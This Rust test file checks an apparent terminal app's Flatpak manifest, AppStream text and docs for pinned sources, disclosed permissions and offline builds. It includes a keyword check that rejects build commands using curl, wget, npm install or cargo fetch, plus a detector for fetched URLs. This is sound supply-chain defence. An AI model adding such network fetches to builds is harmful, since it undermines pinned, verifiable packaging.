// SPDX-FileCopyrightText: 2026 holzcloud.ch
// SPDX-License-Identifier: GPL-3.0-only

//! The facts of the Flatpak files under `packaging/flatpak/` that a later change must not break by accident: the
//! application id is the Tauri identifier everywhere, the permission that removes the sandbox is asked for and
//! disclosed in the manifest and in the AppStream text, the network permission of the running app is asked for and
//! disclosed next to the line, in the AppStream text and on the page (and nothing broader is asked for), the build is
//! pinned, and nothing under `packaging/` holds a signing key or fetches from anywhere but the Zig archive.
//!
//! The files themselves are validated by the Flatpak toolchain in a Linux container (`sh scripts/build-flatpak.sh
//! --check`); that the Flatpak builds and runs is the owner's to check by hand. The manifest is YAML
//! and the project has no YAML dependency (and gets none for this): its few facts are read line by line.
//!
//! Status: unverified. Flatpak ships in 0.0.1 only if it builds and runs on a Linux desktop; see `docs/flatpak.md`.

use std::path::{Path, PathBuf};

use serde_json::Value;

const MANIFEST: &str = include_str!("../../../packaging/flatpak/ch.holzcloud.holzwave.yml");
const METAINFO: &str = include_str!("../../../packaging/flatpak/ch.holzcloud.holzwave.metainfo.xml");
const DESKTOP: &str = include_str!("../../../packaging/flatpak/ch.holzcloud.holzwave.desktop");
const SCRIPT: &str = include_str!("../../../scripts/build-flatpak.sh");
const TAURI_CONF: &str = include_str!("../tauri.conf.json");
const FLATPAK_PAGE: &str = include_str!("../../../docs/flatpak.md");
const SUBMISSION_PAGE: &str = include_str!("../../../docs/flathub-submission.md");
const GENERATOR_PIN: &str = include_str!("../../../packaging/flatpak/generated/generator-pin.txt");
const ENGINE_PIN: &str = include_str!("../../../packaging/engine/pin.txt");

const HOST_PERMISSION: &str = "--talk-name=org.freedesktop.Flatpak";
const NETWORK_PERMISSION: &str = "--share=network";
const SSH_PERMISSION: &str = "--socket=ssh-auth";
const SECRETS_PERMISSION: &str = "--talk-name=org.freedesktop.secrets";

fn identifier() -> String {
    let conf: Value = serde_json::from_str(TAURI_CONF).expect("tauri.conf.json is JSON");
    conf["identifier"].as_str().expect("an identifier").to_owned()
}

fn version() -> String {
    let conf: Value = serde_json::from_str(TAURI_CONF).expect("tauri.conf.json is JSON");
    conf["version"].as_str().expect("a version").to_owned()
}

/// The value of the top-level scalar `key:` of the manifest.
fn manifest_scalar(key: &str) -> Option<String> {
    let prefix = format!("{key}:");
    MANIFEST
        .lines()
        .find_map(|line| line.strip_prefix(&prefix))
        .map(|value| value.trim().trim_matches('\'').trim_matches('"').to_owned())
}

/// The `- item` lines of the top-level list `key:` of the manifest, without the comment lines between them.
fn manifest_list(key: &str) -> Vec<String> {
    let header = format!("{key}:");
    let mut lines = MANIFEST.lines().skip_while(|line| *line != header);
    lines.next().expect("the list is in the manifest");
    lines
        .take_while(|line| line.starts_with(' ') || line.starts_with('#') || line.is_empty())
        .filter_map(|line| line.trim().strip_prefix("- ").map(|item| item.trim().to_owned()))
        .collect()
}

/// Lower case, every run of whitespace one space, trimmed: a line wrap cannot hide a phrase.
fn squashed(text: &str) -> String {
    text.to_lowercase().split_whitespace().collect::<Vec<_>>().join(" ")
}

/// The zero-based indexes of the manifest lines that are the item `- --share=network`.
fn network_items() -> Vec<usize> {
    MANIFEST.lines().enumerate().filter(|(_, line)| line.trim() == format!("- {NETWORK_PERMISSION}")).map(|(at, _)| at).collect()
}

/// The comment block directly above manifest line `line`, without the `#`, squashed.
fn comment_above(line: usize) -> String {
    let lines: Vec<&str> = MANIFEST.lines().collect();
    let mut block: Vec<&str> =
        lines[..line].iter().rev().take_while(|l| l.trim().starts_with('#')).map(|l| l.trim().trim_start_matches('#')).collect();
    block.reverse();
    squashed(&block.join(" "))
}

/// The text of `page` from the line that is `heading` up to, not including, the next line that starts with `## `.
fn a_section(page: &str, heading: &str) -> String {
    let mut lines = page.lines().skip_while(|line| *line != heading);
    assert!(lines.next().is_some(), "{heading} is not a heading of docs/flatpak.md");
    lines.take_while(|line| !line.starts_with("## ")).collect::<Vec<_>>().join("\n")
}

/// The comment block directly above the manifest item `- arg`, squashed.
fn comment_above_item(arg: &str) -> String {
    let at = MANIFEST.lines().position(|l| l.trim() == format!("- {arg}")).unwrap_or_else(|| panic!("{arg} is not a finish argument"));
    comment_above(at)
}

/// The AppStream file without its XML comments (what a validator and a store read; the comments are for the owner).
fn metainfo_elements() -> String {
    let mut out = String::new();
    let mut rest = METAINFO;
    while let Some(start) = rest.find("<!--") {
        out.push_str(&rest[..start]);
        let end = rest[start..].find("-->").expect("an XML comment is closed");
        rest = &rest[start + end + 3..];
    }
    out.push_str(rest);
    out
}

/// The XML comments of the AppStream file, squashed into one string.
fn metainfo_comments() -> String {
    let mut out = String::new();
    let mut rest = METAINFO;
    while let Some(start) = rest.find("<!--") {
        let end = rest[start..].find("-->").expect("an XML comment is closed");
        out.push(' ');
        out.push_str(&rest[start + 4..start + end]);
        rest = &rest[start + end + 3..];
    }
    squashed(&out)
}

/// The text of the `<description>` element of the AppStream file.
fn description() -> &'static str {
    METAINFO.split("<description>").nth(1).and_then(|d| d.split("</description>").next()).expect("a description")
}

#[test]
fn the_application_id_is_the_tauri_identifier_in_all_three_files_and_in_their_names() {
    let id = identifier();
    assert_eq!(id, "ch.holzcloud.holzwave", "the identifier is the application id on every platform");
    assert_eq!(manifest_scalar("app-id").as_deref(), Some(id.as_str()), "manifest app-id");
    assert!(METAINFO.contains(&format!("<id>{id}</id>")), "metainfo id");
    assert!(METAINFO.contains(&format!("<launchable type=\"desktop-id\">{id}.desktop</launchable>")), "metainfo launchable");
    assert!(DESKTOP.lines().any(|line| line == format!("Icon={id}")), "the desktop file's icon is named by the id");
    assert!(DESKTOP.lines().any(|line| line == format!("StartupWMClass={id}")), "the window class is the id");
    // The three files are named by the id, which Flatpak requires of the desktop file, the metainfo and the icons.
    let dir = packaging().join("flatpak");
    for name in [format!("{id}.yml"), format!("{id}.metainfo.xml"), format!("{id}.desktop")] {
        assert!(dir.join(&name).is_file(), "{name} is not in packaging/flatpak");
    }
    // The manifest installs them under the same names.
    for installed in [
        format!("/app/share/applications/{id}.desktop"),
        format!("/app/share/metainfo/{id}.metainfo.xml"),
        format!("/app/share/icons/hicolor/128x128/apps/{id}.png"),
    ] {
        assert!(MANIFEST.contains(&installed), "the manifest does not install {installed}");
    }
    assert!(METAINFO.contains(&format!("<release version=\"{}\"", version())), "the release entry is the current version");
}

#[test]
fn the_manifest_asks_for_the_host_command_permission_and_says_what_it_costs() {
    let args = manifest_list("finish-args");
    assert!(args.iter().any(|a| a == HOST_PERMISSION), "the host-command permission is missing: {args:?}");
    // The comment block right above the permission says that it removes the sandbox.
    let lines: Vec<&str> = MANIFEST.lines().collect();
    let at = lines.iter().position(|l| l.trim() == format!("- {HOST_PERMISSION}")).expect("the permission line");
    let comment: String = lines[..at]
        .iter()
        .rev()
        .take_while(|l| l.trim().starts_with('#'))
        .map(|l| l.to_lowercase())
        .collect();
    assert!(comment.contains("sandbox escape"), "no disclosure next to the permission");
    assert!(comment.contains("host"), "the disclosure does not say what runs on the host");
    // The metainfo description tells the user the same, in plain words.
    let description = METAINFO.split("<description>").nth(1).and_then(|d| d.split("</description>").next()).expect("a description");
    let text = description.to_lowercase();
    assert!(text.contains("commands on the host"), "the description does not mention host commands: {description}");
    assert!(text.contains("org.freedesktop.flatpak"), "the description does not name the permission");
    assert!(text.contains("sandbox"), "the description does not say that the sandbox is gone");
}

#[test]
fn the_permissions_are_exactly_the_documented_ones_and_the_network_is_one_of_them() {
    // Nine permissions. The last two are the SSH agent socket (the in-process SSH client reads it) and the Secret Service on the
    // session bus (the keychain of the Linux build speaks it); each is disclosed next to its line, in the AppStream text and in
    // the table of docs/flatpak.md (`every_finish_argument_is_in_the_page_table`).
    assert_eq!(
        manifest_list("finish-args"),
        [
            "--socket=wayland",
            "--socket=fallback-x11",
            "--share=ipc",
            NETWORK_PERMISSION,
            "--device=dri",
            "--filesystem=home",
            HOST_PERMISSION,
            SSH_PERMISSION,
            SECRETS_PERMISSION
        ],
        "a permission was added or removed: that is a decision; the Flatpak page (docs/flatpak.md) and the AppStream text must change with it"
    );
    // The network is named once as an item, as a finish argument of the running app. It was named a second time as a build
    // argument while the build fetched its sources; since every source is declared and hashed (see
    // `no_build_step_has_network_access_and_every_source_is_declared_and_pinned`), no module asks for it.
    let items = network_items();
    assert_eq!(items.len(), 1, "the network is named once, as a finish argument of the running app: {items:?}");
    let lines: Vec<&str> = MANIFEST.lines().collect();
    let finish = lines.iter().position(|l| *l == "finish-args:").expect("finish-args");
    let build_options = lines.iter().position(|l| *l == "build-options:").expect("the top-level build-options");
    assert!(finish < items[0] && items[0] < build_options, "the network item is not a finish argument");
}

#[test]
fn the_network_permission_is_disclosed_next_to_it_in_the_description_and_on_the_page() {
    let first = *network_items().first().expect("the network item of the running app");
    let comment = comment_above(first);
    for word in ["network", "ssh", "sync", "ai chat", "nothing connects at launch", "--unshare=network"] {
        assert!(comment.contains(word), "the comment above the network permission does not say {word:?}: {comment}");
    }
    let text = squashed(description());
    for word in ["network", "ssh", "sync", "ai chat", "telemetry"] {
        assert!(text.contains(word), "the AppStream description does not say {word:?}: {text}");
    }
    let page = squashed(FLATPAK_PAGE);
    assert!(page.contains(NETWORK_PERMISSION), "docs/flatpak.md does not name {NETWORK_PERMISSION}");
    for stale in ["the running app asks for no network permission", "as every graphical app. no network permission", "no network permission"] {
        assert!(!page.contains(stale), "docs/flatpak.md still says {stale:?}");
    }
    for claim in ["no network permission", "asks for no network"] {
        assert!(!squashed(MANIFEST).contains(claim) && !text.contains(claim), "the manifest or the AppStream text says {claim:?}");
    }
}

#[test]
fn the_page_says_what_connects_and_when() {
    let section = squashed(&a_section(FLATPAK_PAGE, "## What connects, and when"));
    for word in ["launch", "ssh", "sync", "ai chat", "local only", "telemetry", "--unshare=network", "--reset"] {
        assert!(section.contains(word), "the section of docs/flatpak.md on what connects does not say {word:?}");
    }
    let limits = squashed(&a_section(FLATPAK_PAGE, "## Known limits"));
    assert!(limits.contains("keychain"), "the known limits of docs/flatpak.md do not mention the keychain");
    let headings: Vec<&str> = FLATPAK_PAGE.lines().filter(|l| l.starts_with("## ")).collect();
    let at = |heading: &str| headings.iter().position(|h| *h == heading).unwrap_or_else(|| panic!("{heading} is missing"));
    assert!(
        at("## What it costs in sandboxing") + 1 == at("## What connects, and when")
            && at("## What connects, and when") + 1 == at("## How the shell is started"),
        "the section on what connects lies between the cost list and the shell: {headings:?}"
    );
}

#[test]
fn the_runtime_the_extensions_and_the_zig_archive_are_pinned() {
    assert_eq!(manifest_scalar("runtime").as_deref(), Some("org.gnome.Platform"));
    assert_eq!(manifest_scalar("sdk").as_deref(), Some("org.gnome.Sdk"));
    let version = manifest_scalar("runtime-version").expect("a runtime version");
    assert!(version.chars().all(|c| c.is_ascii_digit()), "a GNOME runtime branch is a number: {version}");
    assert!(
        version.parse::<u32>().expect("a number") >= 49,
        "the Tauri guide's 46 and 47 are stale; the runtime is the newest stable one"
    );
    assert_eq!(
        manifest_list("sdk-extensions"),
        ["org.freedesktop.Sdk.Extension.rust-stable", "org.freedesktop.Sdk.Extension.node26"]
    );
    assert_eq!(manifest_scalar("command").as_deref(), Some("holzwave-app"), "the binary Tauri builds");
    // Every archive is Zig 0.17.1 (the engine pin requires it), from ziglang.org, with its sha256 in the next line. The manifest
    // names four more addresses, the four engine files (a sha256 each, checked below); every other source is a generated file
    // that is included by name.
    let lines: Vec<&str> = MANIFEST.lines().collect();
    let urls: Vec<usize> = (0..lines.len()).filter(|&i| lines[i].trim().starts_with("url:")).collect();
    let zig: Vec<usize> = urls.iter().copied().filter(|&i| lines[i].contains("ziglang.org")).collect();
    assert_eq!(zig.len(), 2, "one Zig archive per architecture");
    assert_eq!(
        urls.len(),
        8,
        "the two Zig archives, the two Rust archives and the four engine files are the only addresses the manifest names"
    );
    for i in zig {
        let url = lines[i].trim().trim_start_matches("url:").trim();
        assert!(url.starts_with("https://ziglang.org/download/0.17.1/zig-"), "{url}");
        assert!(url.ends_with("-linux-0.17.1.tar.xz"), "{url}");
        let sha = lines[i + 1].trim().strip_prefix("sha256:").map(str::trim).expect("the sha256 follows the url");
        assert!(sha.len() == 64 && sha.chars().all(|c| matches!(c, '0'..='9' | 'a'..='f')), "{sha}");
    }
    let arches: Vec<&str> = lines.iter().filter(|l| l.contains("only-arches:")).map(|l| l.trim()).collect();
    assert_eq!(
        arches,
        ["only-arches: [x86_64]", "only-arches: [aarch64]", "only-arches: [x86_64]", "only-arches: [aarch64]"],
        "both architectures are declared, on the Zig archives and the Rust archives only"
    );
}

#[test]
fn the_rust_compiler_comes_from_two_pinned_archives_and_the_holzwave_module_refuses_another_version() {
    // The Rust SDK extension of Flathub is older than the binding of the engine needs, so the manifest brings the compiler of the
    // release builds. The version is the one the Linux container image builds with.
    let wanted = include_str!("../../../scripts/linux-container-test.sh")
        .lines()
        .find_map(|l| l.strip_prefix("RUST_VERSION="))
        .expect("the Rust version of the container image")
        .to_owned();
    assert!(wanted.split('.').count() == 3 && wanted.split('.').all(|p| !p.is_empty() && p.chars().all(|c| c.is_ascii_digit())), "{wanted}");
    let lines: Vec<&str> = MANIFEST.lines().collect();
    let at = lines.iter().position(|l| *l == "  - name: rust").expect("the rust module");
    let end = lines[at + 1..].iter().position(|l| l.starts_with("  - name:")).map_or(lines.len(), |n| at + 1 + n);
    let module = &lines[at..end];
    for (arch, only) in [("x86_64", "only-arches: [x86_64]"), ("aarch64", "only-arches: [aarch64]")] {
        let url = format!("https://static.rust-lang.org/dist/rust-{wanted}-{arch}-unknown-linux-gnu.tar.xz");
        let i = module.iter().position(|l| l.trim() == format!("url: {url}")).unwrap_or_else(|| panic!("the module has no archive {url}"));
        let sha = module[i + 1].trim().strip_prefix("sha256:").map(str::trim).expect("the sha256 follows the url");
        assert!(sha.len() == 64 && sha.chars().all(|c| matches!(c, '0'..='9' | 'a'..='f')), "{sha}");
        assert_eq!(module[i + 2].trim(), only, "one archive per architecture");
        assert_eq!(module[i - 1].trim(), "- type: archive");
    }
    // Only the compiler, the package manager and the standard library of the machine's own target are installed, below /app/opt/rust
    // (a build tool: it is cleaned up and does not ship).
    let text = module.join("\n");
    assert!(text.contains("--prefix=/app/opt/rust") && text.contains("--components=rustc,cargo,rust-std-$(uname -m)-unknown-linux-gnu"), "{text}");
    assert!(text.contains("- /opt/rust"), "the compiler is cleaned up");
    // The holzwave module puts it first on PATH and its first command fails unless the compiler is this version.
    let holzwave = holzwave_module().join("\n");
    assert!(holzwave.contains("prepend-path: /app/opt/rust/bin"), "the compiler of the archive comes first on PATH");
    let commands = holzwave_build_commands();
    assert_eq!(commands[0], format!("test \"$(rustc --version | cut -d' ' -f2)\" = {wanted}"), "the first build command checks the version of rustc");
    // The module comes before the one that uses it, and it is named with the signature check it rests on.
    let names: Vec<&str> = lines.iter().filter_map(|l| l.strip_prefix("  - name: ")).collect();
    assert_eq!(names, ["zig", "rust", "holzwave"], "the compiler modules come before the app");
    let comment = squashed(&lines[..at].iter().rev().take_while(|l| l.trim().starts_with('#')).map(|l| l.trim().trim_start_matches('#')).collect::<Vec<_>>().into_iter().rev().collect::<Vec<_>>().join(" "));
    for word in ["signature", "no unsigned fallback", "108f 6620 5eae b0aa a8dd 5e1c 85ab 96e6 fa1b e5fe", "sha256"] {
        assert!(comment.contains(word), "the comment above the rust module does not say {word:?}: {comment}");
    }
}

const APP_COMMAND: &str = include_str!("../../../packaging/flatpak/generated/app-build-command.txt");

/// The value of `key=` in the pin of the terminal engine.
fn engine_pin(key: &str) -> String {
    ENGINE_PIN
        .lines()
        .filter(|l| !l.starts_with('#'))
        .find_map(|l| l.strip_prefix(&format!("{key}=")))
        .unwrap_or_else(|| panic!("{key} is not in packaging/engine/pin.txt"))
        .trim()
        .to_owned()
}

/// The lines of the `holzwave` module (from its `- name: holzwave` line to the end of the file, it is the last module).
fn holzwave_module() -> Vec<&'static str> {
    let lines: Vec<&str> = MANIFEST.lines().collect();
    let at = lines.iter().position(|l| *l == "  - name: holzwave").expect("the holzwave module");
    lines[at..].to_vec()
}

/// The `- command` items of the `build-commands:` list of the `holzwave` module.
fn holzwave_build_commands() -> Vec<String> {
    let module = holzwave_module();
    let at = module.iter().position(|l| l.trim() == "build-commands:").expect("the build commands");
    module[at + 1..].iter().filter_map(|l| l.trim().strip_prefix("- ")).map(str::to_owned).collect()
}

/// The text of the `- type: <kind>` source blocks of the holzwave module: each block runs to the next `      - ` item or the
/// end of the sources.
fn holzwave_sources() -> Vec<Vec<&'static str>> {
    let module = holzwave_module();
    let start = module.iter().position(|l| l.trim() == "sources:").expect("the sources") + 1;
    let end = module.iter().position(|l| l.trim() == "build-commands:").expect("the build commands");
    let mut blocks: Vec<Vec<&str>> = Vec::new();
    for line in &module[start..end] {
        if line.trim().is_empty() || line.trim().starts_with('#') {
            continue;
        }
        if line.starts_with("      - ") {
            blocks.push(vec![line]);
        } else {
            blocks.last_mut().expect("a block").push(line);
        }
    }
    blocks
}

#[test]
fn no_build_step_has_network_access_and_every_source_is_declared_and_pinned() {
    // Test reason (this test replaces the old assertion that the build module asked for the network): no module of the
    // manifest has build arguments at all, and the network appears once, as a finish argument of the running app.
    assert!(!MANIFEST.contains("build-args"), "a module asks for build arguments (the build network is one of them)");
    assert!(!MANIFEST.lines().any(|l| l.contains("--share=network") && !l.trim().starts_with('#') && l.trim() != "- --share=network"), "the network is named in another way");
    assert_eq!(network_items().len(), 1, "the network is a finish argument and nothing else");
    // Every source of the holzwave module is one of: the local directory (marked), a file of the engine release, or a generated
    // file included by name. No source is a git repository and no source is fetched at build time.
    let blocks = holzwave_sources();
    assert_eq!(blocks.len(), 7, "the directory, the four engine files and the two generated files: {blocks:?}");
    let mut dirs = 0;
    let mut files = Vec::new();
    let mut included = Vec::new();
    let release = engine_pin("base-url");
    for block in &blocks {
        let first = block[0].trim().trim_start_matches("- ");
        if first == "type: dir" {
            dirs += 1;
        } else if first == "type: file" {
            let field = |key: &str| block.iter().find_map(|l| l.trim().strip_prefix(key)).map(|v| v.trim().to_owned());
            let url = field("url:").expect("a file source has a url");
            let name = url.strip_prefix(release.as_str()).unwrap_or_else(|| panic!("{url} is not below the release folder {release} of the pin"));
            assert!(!name.is_empty() && !name.contains('/'), "a file directly in the release folder: {url}");
            let sha = field("sha256:").unwrap_or_else(|| panic!("an engine file without a sha256: {url}"));
            assert!(sha.len() == 64 && sha.chars().all(|c| matches!(c, '0'..='9' | 'a'..='f')), "a sha256 is 64 lower-case hex digits: {url}: {sha}");
            assert_eq!(field("dest:").as_deref(), Some("engine-downloads"), "the engine files go to the folder scripts/engine.sh reads: {url}");
            assert!(block.iter().all(|l| !l.trim().starts_with("only-arches:")), "an engine file is the same on every architecture: {url}");
            files.push((name.to_owned(), sha));
        } else if let Some(file) = first.strip_prefix("generated/") {
            included.push(file.to_owned());
            assert!(first.ends_with(".json") && block.len() == 1, "an included source is a plain file name: {block:?}");
            assert!(packaging().join("flatpak").join(first).is_file(), "{first} is included but does not exist");
        } else {
            panic!("a source that is neither the local directory, a file of the engine release nor a generated file: {block:?}");
        }
    }
    assert_eq!(dirs, 1, "one local directory");
    assert_eq!(files.len(), 4, "the four files of the engine release");
    // The four files are those of the pin, by name and, for the two archives, by sha256 (the signatures are checked by the
    // script against the pin's key).
    let (source, deps) = (engine_pin("source-file"), engine_pin("deps-file"));
    let names: Vec<&str> = files.iter().map(|(name, _)| name.as_str()).collect();
    assert_eq!(names, [source.as_str(), &format!("{source}.minisig"), deps.as_str(), &format!("{deps}.minisig")], "the four files of the pin, in this order");
    assert_eq!(files[0].1, engine_pin("source-sha256"), "the source archive has the pinned sha256");
    assert_eq!(files[2].1, engine_pin("deps-sha256"), "the dependency archive has the pinned sha256");
    assert_ne!(files[1].1, files[3].1, "two different signature files");
    assert_eq!(included, ["cargo-sources.json", "node-sources.json"], "the two generated files, in this order");
    // The one `dir` source is the local recipe's and says what the owner replaces it with.
    let at = MANIFEST.lines().position(|l| l.trim() == "- type: dir").expect("the dir source");
    let comment = comment_above(at);
    for word in ["local recipe only", "git", "submission", "tag", "commit", "no tag or commit is written here"] {
        assert!(comment.contains(word), "the comment above the dir source does not say {word:?}: {comment}");
    }
    // The compiler modules have only archives with a sha256 each (the other tests pin the versions).
    let lines: Vec<&str> = MANIFEST.lines().collect();
    let archives = lines.iter().filter(|l| l.trim() == "- type: archive").count();
    assert_eq!(archives, 4, "the Zig and the Rust archives are the manifest's only archive sources");
    // No generated source file is hand-written: each is covered by the tests of its own file, and the pin file names the tool.
    assert!(GENERATOR_PIN.contains("flatpak-builder-tools-commit="), "the generated files come from a pinned tool");
}

#[test]
fn the_holzwave_module_builds_with_the_recorded_command_offline_and_fetches_nothing() {
    let commands = holzwave_build_commands();
    // The cargo command is the one the earlier tracer recorded, character for character.
    let recorded: Vec<&str> = APP_COMMAND.lines().filter(|l| !l.trim().is_empty() && !l.starts_with('#')).collect();
    assert_eq!(recorded.len(), 1, "one recorded command");
    assert!(commands.iter().any(|c| c == recorded[0]), "the manifest does not run the recorded command {:?}: {commands:?}", recorded[0]);
    assert!(recorded[0].contains("cargo build --locked") && recorded[0].contains("--release") && recorded[0].contains("--offline") && recorded[0].contains("-p holzwave-app"));
    assert!(recorded[0].contains("--features tauri/custom-protocol"), "the feature that embeds the page: without it the app is a development build");
    // The page build and the package install read the declared sources only.
    assert!(commands.iter().any(|c| c == "npm --prefix app ci --offline --ignore-scripts --no-audit --no-fund"), "the offline install without scripts: {commands:?}");
    assert!(commands.iter().any(|c| c == "npm --prefix app run build"), "the page build");
    let position = |wanted: &str| commands.iter().position(|c| c.starts_with(wanted)).unwrap_or_else(|| panic!("{wanted} is missing"));
    assert!(
        position("npm --prefix app ci") < position("npm --prefix app run build") && position("npm --prefix app run build") < position("cargo build"),
        "the order: install the packages, build the page (the app embeds it), build the app"
    );
    // Nothing reaches for a registry.
    for command in &commands {
        assert!(!command.contains("npm install") && !command.contains("cargo fetch") && !command.contains("curl") && !command.contains("wget"), "a command that fetches: {command}");
        if command.starts_with("npm ") && command.contains(" ci") {
            assert!(command.contains("--offline"), "an npm install that may use the network: {command}");
        }
        if command.starts_with("cargo ") {
            assert!(command.contains("--offline") && command.contains("--locked"), "a cargo command that may use the network or change the lock file: {command}");
        }
    }
    // The engine is built first, by scripts/engine.sh, offline from the declared files; the next build command fails unless the
    // folder `sh scripts/engine.sh path` prints is the GHOSTTY_DIR of the module (the module sets it, because each build command
    // runs in a shell of its own, and the recorded cargo command reads it).
    let engine = position("sh scripts/engine.sh build");
    assert_eq!(commands[engine], "sh scripts/engine.sh build", "the engine build is a command of its own: {commands:?}");
    assert!(position("test \"$(rustc --version") < engine, "the version of the compiler is checked before the engine verifier is built with it: {commands:?}");
    assert!(
        commands[engine + 1].starts_with("test ") && commands[engine + 1].contains("sh scripts/engine.sh path") && commands[engine + 1].contains("$GHOSTTY_DIR"),
        "the command after the engine build checks its folder: {}",
        commands[engine + 1]
    );
    assert!(position("sh scripts/engine.sh build") < position("npm --prefix app ci"), "the engine comes before the npm and cargo lines");
    // The environment of the engine build and of the recorded command is set, to folders that the declared sources fill.
    let module = holzwave_module().join("\n");
    let global = MANIFEST.split("\nmodules:").next().expect("the top of the manifest");
    let prefix = format!("/run/build/holzwave/engine-root/{}-{}/native", engine_pin("version"), engine_pin("optimize"));
    for (name, value) in [
        ("HOLZWAVE_ENGINE_DOWNLOADS", "/run/build/holzwave/engine-downloads"),
        ("HOLZWAVE_ENGINE_OFFLINE", "'1'"),
        ("HOLZWAVE_ENGINE_ROOT", "/run/build/holzwave/engine-root"),
        ("GHOSTTY_DIR", prefix.as_str()),
    ] {
        assert!(module.contains(&format!("{name}: {value}")), "the module does not set {name}: {value}");
    }
    // Where the engine files are declared to land is the folder the engine script reads.
    assert!(module.contains("dest: engine-downloads"), "the engine files land in engine-downloads, below the build folder");
    assert!(MANIFEST.lines().any(|l| l.trim() == "- .engine"), "the local engine build folder is not copied into the sandbox");
    assert!(global.contains("CARGO_HOME: /run/build/holzwave/cargo"), "the cargo home is where cargo-sources.json lays out the vendor folder and configuration");
    assert!(global.contains("CARGO_NET_OFFLINE: 'true'"), "cargo is told to stay offline");
    assert!(global.contains("npm_config_cache: /run/build/holzwave/flatpak-node/npm-cache"), "the npm cache is where node-sources.json lays it out");
    // The Zig compiler is a build tool of its own module and does not stay in the app.
    assert!(MANIFEST.contains("- /opt/zig"), "the Zig module is cleaned up");
}

#[test]
fn the_engine_files_of_the_manifest_are_the_ones_of_the_pin() {
    // The four `type: file` sources: each address is the base-url of the pin plus the file name, the two archives have the pinned
    // sha256, and a signature file is the name of its archive plus `.minisig`.
    let release = engine_pin("base-url");
    let (source, deps) = (engine_pin("source-file"), engine_pin("deps-file"));
    let blocks: Vec<Vec<&str>> = holzwave_sources().into_iter().filter(|b| b[0].trim().trim_start_matches("- ") == "type: file").collect();
    let field = |block: &[&str], key: &str| block.iter().find_map(|l| l.trim().strip_prefix(key)).map(|v| v.trim().to_owned());
    let files: Vec<(String, String)> = blocks
        .iter()
        .map(|b| (field(b, "url:").expect("a url"), field(b, "sha256:").expect("a sha256")))
        .collect();
    let expected = [source.clone(), format!("{source}.minisig"), deps.clone(), format!("{deps}.minisig")];
    assert_eq!(files.len(), expected.len(), "four engine files: {files:?}");
    for ((url, _), name) in files.iter().zip(&expected) {
        assert_eq!(url, &format!("{release}{name}"), "the address of {name} is the pin's base-url plus the name");
    }
    assert_eq!(files[0].1, engine_pin("source-sha256"), "the source archive has the sha256 of the pin");
    assert_eq!(files[2].1, engine_pin("deps-sha256"), "the dependency archive has the sha256 of the pin");
    assert!(release.starts_with("https://") && release.ends_with('/'), "the release folder is an https folder: {release}");
    // Nothing else of the manifest comes from the engine repository: no git source, no list of Zig packages.
    assert!(!MANIFEST.lines().any(|l| l.trim() == "- type: git"), "the manifest has no git source");
}

#[test]
fn the_header_says_it_is_a_reference_and_not_a_submission() {
    let header = squashed(&MANIFEST.lines().take_while(|l| l.starts_with('#')).map(|l| l.trim_start_matches('#')).collect::<Vec<_>>().join(" "));
    for statement in [
        "a reference for the owner to read",
        "the owner writes and submits the flathub manifest by hand",
        "does not accept a manifest or a pull request written by an ai agent",
        "holzwave is built with ai help and says so",
        "no agent opens, prepares or automates a submission",
        "unverified until the owner's run",
        "x86_64 is built only by flathub and is untried here",
        "never started on any desktop",
    ] {
        assert!(header.contains(statement), "the header of the manifest does not say {statement:?}");
    }
    // No label of the private planning tree in this public file: no plan id, threat id or decision id.
    for (at, _) in MANIFEST.match_indices("13-") {
        let digits = MANIFEST[at + 3..].chars().take(2).all(|c| c.is_ascii_digit());
        let before = MANIFEST[..at].chars().next_back().is_some_and(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-');
        assert!(!digits || before, "a plan label in the manifest: {}", &MANIFEST[at..at + 5]);
    }
    assert!(!MANIFEST.contains("T-13-") && !MANIFEST.contains("D-0") && !MANIFEST.contains("D-1"), "a threat or decision label in the manifest");
}

#[test]
fn the_desktop_file_is_a_terminal_in_the_system_category() {
    assert!(DESKTOP.lines().any(|l| l == "Categories=System;TerminalEmulator;"), "the category line");
    assert!(DESKTOP.lines().any(|l| l.starts_with("Keywords=") && l.contains("terminal")), "keywords");
    assert!(DESKTOP.lines().any(|l| l == "Exec=holzwave-app"), "the command of the manifest");
    assert!(DESKTOP.lines().any(|l| l == "Type=Application"));
}

fn packaging() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../packaging")
}

fn files_under(dir: &Path, found: &mut Vec<PathBuf>) {
    for entry in std::fs::read_dir(dir).expect("read packaging") {
        let path = entry.expect("entry").path();
        if path.is_dir() {
            files_under(&path, found);
        } else {
            found.push(path);
        }
    }
}

/// The addresses in `text` that start with a scheme.
fn urls_in(text: &str) -> Vec<String> {
    let mut found = Vec::new();
    for scheme in ["https://", "http://", "ftp://", "git://", "ssh://"] {
        for (at, _) in text.match_indices(scheme) {
            let end = text[at..].find(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | ')')).map_or(text.len(), |e| at + e);
            found.push(text[at..end].to_owned());
        }
    }
    found
}

/// The addresses in `text` that something retrieves. A fetch is a statement (continuation lines joined) that runs `curl` or
/// `wget` or starts with `ADD`, or a `url:` field of a manifest. Comments, labels, chart metadata and example values are
/// not fetches and are not looked at. The skip is by context only, never by host.
fn fetched_urls(text: &str) -> Vec<String> {
    let mut found = Vec::new();
    let mut statement = String::new();
    let flush = |statement: &mut String, found: &mut Vec<String>| {
        let s = statement.trim();
        let fetches = s.starts_with("ADD ")
            || s.split(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '-')).any(|w| w == "curl" || w == "wget");
        if fetches {
            found.extend(urls_in(s));
        }
        statement.clear();
    };
    for line in text.lines() {
        let t = line.trim();
        if t.starts_with('#') {
            continue;
        }
        let field = t.trim_start_matches("- ").trim_start_matches('"');
        if field.starts_with("url:") || field.starts_with("url\":") {
            found.extend(urls_in(t));
        }
        match t.strip_suffix('\\') {
            Some(rest) => {
                statement.push_str(rest);
                statement.push(' ');
            }
            None => {
                statement.push_str(t);
                flush(&mut statement, &mut found);
            }
        }
    }
    flush(&mut statement, &mut found);
    found
}

/// The one address besides the Zig archive that the packaging may fetch from: the pinned `rustup-init` of the server image.
const RUSTUP_INIT_URL: &str = "https://static.rust-lang.org/rustup/archive/${RUSTUP_VERSION}/${triple}";

/// The folder of the engine release that the pin names, where the four engine files of the manifest come from.
fn engine_release_folder() -> String {
    engine_pin("base-url")
}

/// The folder of the official Rust release archives. An archive of the compiler is `rust-<version>-<triple>.tar.xz` in it.
const RUST_RELEASE_FOLDER: &str = "https://static.rust-lang.org/dist/rust-";

